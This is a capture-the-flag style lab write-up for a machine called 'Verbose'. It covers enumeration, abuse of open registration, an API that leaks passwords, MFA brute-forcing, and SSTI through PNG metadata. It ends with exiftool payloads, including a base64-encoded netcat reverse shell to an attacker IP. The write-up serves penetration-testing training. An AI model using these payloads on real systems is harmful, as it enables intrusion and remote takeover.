# Verbose

---

*lab link: * https://www.hacksmarter.org/courses/5018ef14-b136-4331-aef0-8fb0a88a3efb/take/verbose

---

### Port enumaration
##### rustscan
```bash
rustscan -a 10.1.1.96 -g -- -Pn                                     
10.1.1.96 -> [22,80]
```

##### nmap
```bash
sudo nmap -sTCV -Pn -open -T4 10.1.1.96 -p 22,80
[sudo] password for kali: 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-24 15:18 -0500
Nmap scan report for 10.1.1.96
Host is up (0.029s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 21:9a:f0:5c:c3:9d:5c:37:f2:17:75:75:a5:23:2a:12 (ECDSA)
|_  256 2d:c4:6c:e7:80:1b:d4:bf:00:b5:a7:1a:cf:6e:18:2b (ED25519)
80/tcp open  http    Werkzeug httpd 3.1.5 (Python 3.12.3)
|_http-server-header: Werkzeug/3.1.5 Python/3.12.3
|_http-title: Did not follow redirect to /login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

*note:* 
* OpenSSH port v 9.6.1, could be affected by CVE-2024-6387 : may allow unauthenticated remote code execution
*  Python web server on port 80
---

### Path enumeration

Using `**feroxbuster**` to enumerate possible paths.

![[Pasted image 20261224153012.png]]

---
### Used Technologies

`whatweb` could be usful to identify used technologie on the web app.
![[Pasted image 20261224154656.png]]
### Manual enumeration
##### default password

It is possible to guess existing users from web application login error message, which is different if we try a random username or a possible one like "admin". 
![[Pasted image 20261224154310.png]]![[Pasted image 20261224154316.png]]


No default credentials were valid

##### Abusing user registration

We can register a new user without any validation and log in with it.

![[Pasted image 20261224155021.png]]

![[Pasted image 20261224155048.png]]

---
### Authenticated path enumaration
since we got a valid user, we can adding `-b` to `feroxbuster` in order to enumerate the web application path as an authenticated user using its cookie.

We found an interesting "API" path.
![[Pasted image 20261224160943.png]]

Accessing the URL, we get in clear text users, their IDs and their passwords.
![[Pasted image 20261224161045.png]]

We encounter an MFA page when we log in with "admin" credentials.
![[Pasted image 20261224162726.png]]

No worries, we can try to brute force it.

For this, I used "Automate" module from `Caido` with a numeric payload from 0 to 9999.

![[Pasted image 20261224162921.png]]

We can see the response length for unvalid MFA is 3471. So by checking other length, we can see a diffrent one with a 302 status code whitch indicate a rededicate.

![[Pasted image 20261224162554.png]]

We can then valid it in the web browser and we are connected as "admin".

![[Pasted image 20261224163404.png]]

---
### 3d path enumeration

Now that we have "admin" cookie, let's try again to enumerate other paths with `feroxbuster`.
Nothing more stand out for me.
![[Pasted image 20261224164146.png]]

---

### SSTI leading to RCE
##### understating the "logo" feature 

As admin with can upload a PNG file and preview it.

![[Pasted image 20261226120458.png]]

After trying some LFI payload, we can see an error message indication a python backbone to our query
![[Pasted image 20261226120632.png]]

![[Pasted image 20261226122114.png]]


##### Payload in metadata

after reading the following article, I tried to add the payload directily in the metadate of the uploaded PNG.
https://rodelllemit.medium.com/web-app-pentesting-test-cases-for-file-upload-9b5734a0a144

After some tries of guessing the the right tag to use and different payload, I was able to execute the command `id` remotely, with the "root" outcome.
```bash
exiftool -Artist="{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}  " download.png
```

![[Pasted image 20261226131956.png]]

##### Reverse Shell

For the reverse shell, I strated `penelope` and generated the payload with it.
```bash
penelope -p 80 -i tun0
```
![[Pasted image 20261226140123.png]]

Then, as previsouly done, I add the Revshell pyload in the PNG metadata.
```bash
exiftool -Artist="{{ request.application.__globals__.__builtins__.__import__('os').popen('printf KHJtIC90bXAvXztta2ZpZm8gL3RtcC9fO2NhdCAvdG1wL198c2ggMj4mMXxuYyAxMC4yMDAuMTUxLjExNSA4MCA+L3RtcC9fKSA+L2Rldi9udWxsIDI+JjEgJg==|base64 -d|sh').read() }}  " download.png
```

We upload the new file and as soof it is uploated, we got a reverse shell as "root".

![[Pasted image 20261226132740.png]]

---
Happy hunting!
